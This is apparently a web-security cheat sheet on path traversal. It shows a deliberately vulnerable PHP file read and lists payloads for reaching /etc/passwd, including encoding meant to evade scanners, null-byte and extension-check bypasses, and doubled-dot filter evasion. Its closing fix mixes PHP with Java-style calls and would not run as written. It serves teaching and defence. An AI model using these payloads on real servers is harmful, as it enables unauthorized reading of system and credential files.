# Path Traversal

--8<-- "components/legal-disclaimers.md:active"

## Introduction

Path traversal consists in manipulating the filepath of different assets to navigate through the webserver's filesystem remotely.

```html
<img src="/images?path=dog.png"/>
```

If the back treats such requests like this :

```php
<?= file_get_contents("/var/www/images" . $_GET["path"]); ?>
```

We can manipulate the filepath to go through the filesystem :

```html
<img src="/images?path=../../../etc/passwd"/>
<!-- Createns /var/www/images/../../../etc/passwd, which is equivalent to /etc/passwd -->
```

!!! note "File path separator"
	- `/` for unix/bsd/mac.
	- `\` and `/` for Windows.

!!! tip "Combine techniques"
	All the techniques displayed here can be easily combined for more efficiency.
## Traversal techniques

### Absolute Path

>**Goal** : Go directly to the source.

```html
<img src="/images?path=dog.png"/>
```

- `/etc/passwd`

```html
<img src="/images?path=/etc/passwd"/>
```

### Relative path

> **Goal** : Se baser sur le chemin relatif de la source d'images.

```html
<img src="/images?path=dog.png"/>
```

- `../../../etc/passwd`

```html
<img src="/images?path=../../../etc/passwd"/>
```

### Initial file inclusion

> **Goal** : Find and prepend the beginning of the usual path.

```html
<img src="/images?path=dog.png"/>
```

- `/var/www/images/../../../etc/passwd`

```html
<img src="/images?path=/var/www/images/../../../etc/passwd"/>
```

### Doubling characters

> **Goal** : Evade symbol deletion of `..` from the string.

```html
<img src="/images?path=dog.png"/>
```

- `....//....//....//etc/passwd`

```html
<img src="/images?path=....//....//....//etc/passwd"/>
<!-- ..(../)/ : After deletion of pattern "../" (between brackets), it becomes ../
```

### Escaping the folder character

> **Goal** : Escape the `/` character.

```html
<img src="/images?path=dog.png"/>
```

- `..\/..\/..\/etc\/passwd`

```html
<img src="/images?path=..\/..\/..\/etc\/passwd"/>
```

### Encoding

> **Goal** : Encode the path once or twice to evade scanners.

```html
<img src="/images?path=dog.png"/>
```

- Encoded once : `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`

```html
<img src="/images?path=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"/>
```

- Encoded twice : `%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd`

```html
<img src="/images?path=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd"/>
```

### Manipulate file extension

> **Goal** : Falsify extension check.

```html
<img src="/images?path=dog.png"/>
```

- With early string termination `\0` : `../../../etc/passwd%00.png`

```html
<img src="/images?path=../../../etc/passwd%00.png"/>
```

- By inserting yet another `GET` query : `../../../etc/passwd&format=png`

```html
<img src="/images?path=../../../etc/passwd&format=png"/>
```

- With `#` : `../../../etc/passwd#.png`

```html
<img src="/images?path=../../../etc/passwd#.png"/>
```

## How to resolve

Use canonical paths to check that the resolved path corresponds to the allowed prefix.

```php
<?php

...

$baseDir = "/var/www/images";
$userInput = $_GET["filename"];

// Resolves the user path.
$userPath = resolvePath($userInput);

if ($userPath.getCanonicalPath().startsWith($baseDir))
{
	// Safe code
}
```
